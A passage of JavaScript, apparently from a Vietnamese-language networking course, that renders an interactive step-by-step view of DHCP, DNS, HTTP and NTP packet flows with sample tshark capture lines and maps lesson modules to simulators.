                    { dir: 'R', name: '1. NTP Client Request (Mode 3)', detail: 'UDP 123 → 123 — Ghi nhãn thời gian gửi t1 (Originate Timestamp)', tshark: '0.0000 10.0.0.50 -> 162.159.200.1 NTP 90 NTP Version 4, client (t1)' },
                    { dir: 'L', name: '2. NTP Server Reply (Mode 4)', detail: 'UDP 123 → 123 — Trả về t2 (nhận) & t3 (gửi); Client đo t4 → tính offset đồng hồ chính xác mức ms!', tshark: '0.0182 162.159.200.1 -> 10.0.0.50 NTP 90 NTP Version 4, server (Stratum 1, offset=+0.002s)' }
                ]
            }
        };

        const state = { proto: 'dhcp', step: 0 };

        function render() {
            const p = PROTOS[state.proto];
            const cur = p.steps[state.step] || p.steps[0];
            const stepsHtml = p.steps.map((s, i) => {
                const act = i === state.step;
                const arrow = s.dir === 'R' ? '━━━━━━━━━━▶' : '◀━━━━━━━━━━';
                return `<button type="button" class="w-full text-left rounded-xl border p-2.5 transition-all ${act ? 'border-cyan-400 bg-cyan-500/15' : 'border-slate-800 bg-slate-900/50 hover:border-slate-700'}" data-pr-step="${i}">
                    <div class="grid grid-cols-[1fr_auto_1fr] items-center gap-2 text-xs">
                        <span class="font-mono ${s.dir === 'R' ? 'text-cyan-300 font-bold' : 'text-slate-400'}">${esc(p.left)}</span>
                        <span class="font-mono text-[11px] px-2 py-0.5 rounded ${act ? 'bg-cyan-500/25 text-cyan-200' : 'bg-slate-800 text-slate-300'}">${arrow} ${esc(s.name)}</span>
                        <span class="font-mono text-right ${s.dir === 'L' ? 'text-amber-300 font-bold' : 'text-slate-400'}">${esc(p.right)}</span>
                    </div>
                    ${act ? `<div class="text-xs text-slate-200 mt-1.5">${esc(s.detail)}</div>` : ''}
                </button>`;
            }).join('');

            container.innerHTML = `
            <div class="rounded-2xl border border-sky-500/35 bg-slate-950/80 p-4 space-y-3">
                <div class="flex flex-wrap items-center justify-between gap-2">
                    <div>
                        <div class="text-xs font-mono uppercase tracking-wider text-sky-300 font-bold">🔄 Interactive Sequence · Luồng gói tin DHCP / DNS / HTTP / NTP</div>
                        <div class="text-xs text-slate-400">Bấm từng bước để xem chiều gói tin, cổng nguồn/đích và dòng bắt gói <code>tshark</code> tương ứng.</div>
                    </div>
                    <div class="flex items-center gap-1.5">
                        <button type="button" class="btn-secondary text-xs py-1 px-2.5" data-pr-nav="-1" ${state.step === 0 ? 'disabled' : ''}>◀ Bước trước</button>
                        <button type="button" class="btn-primary text-xs py-1 px-2.5" data-pr-nav="1" ${state.step >= p.steps.length - 1 ? 'disabled' : ''}>Bước tiếp ▶</button>
                    </div>
                </div>

                <div class="flex flex-wrap gap-1.5">
                    ${Object.entries(PROTOS).map(([k, v]) => `<button type="button" class="ddos-sc-btn ${state.proto === k ? 'active' : ''}" data-pr-proto="${k}">${v.label}</button>`).join('')}
                </div>

                <div class="space-y-2">${stepsHtml}</div>

                <div class="rounded-xl border border-slate-800 bg-[#060b14] p-3 font-mono text-[11.5px] text-emerald-300">
                    <span class="text-slate-500"># tshark capture (Bước ${state.step + 1}/${p.steps.length}):</span><br/>
                    ${esc(cur.tshark)}
                </div>
            </div>`;
        }

        if (!container.dataset.prBound) {
            container.dataset.prBound = '1';
            container.addEventListener('click', (e) => {
                const pBtn = e.target.closest('[data-pr-proto]');
                if (pBtn) { state.proto = pBtn.dataset.prProto; state.step = 0; render(); return; }
                const sBtn = e.target.closest('[data-pr-step]');
                if (sBtn) { state.step = Number(sBtn.dataset.prStep); render(); return; }
                const nBtn = e.target.closest('[data-pr-nav]');
                if (nBtn) {
                    const max = PROTOS[state.proto].steps.length - 1;
                    state.step = Math.max(0, Math.min(max, state.step + Number(nBtn.dataset.prNav)));
                    render();
                }
            });
        }
        render();
    }

    // Registry mapping (moduleId, lessonIndex) -> simulator key
    const MAP = {
        'wbs1_net:1': mountRouting,
        'wbs1_ddos:1': mountOwasp,
        'wbs2_os:0': mountHardening,
        'wbs2_apps:0': mountProtocols
    };

    function has(modId, li) {
        return !!MAP[`${modId}:${li}`];
    }

    function mountAll(root) {
        if (!root) return;
        root.querySelectorAll('[data-wbs-sim]').forEach((el) => {
            const fn = MAP[el.dataset.wbsSim];
            if (fn) fn(el);
        });
    }

    window.WbsSims = { has, mountAll };
})();
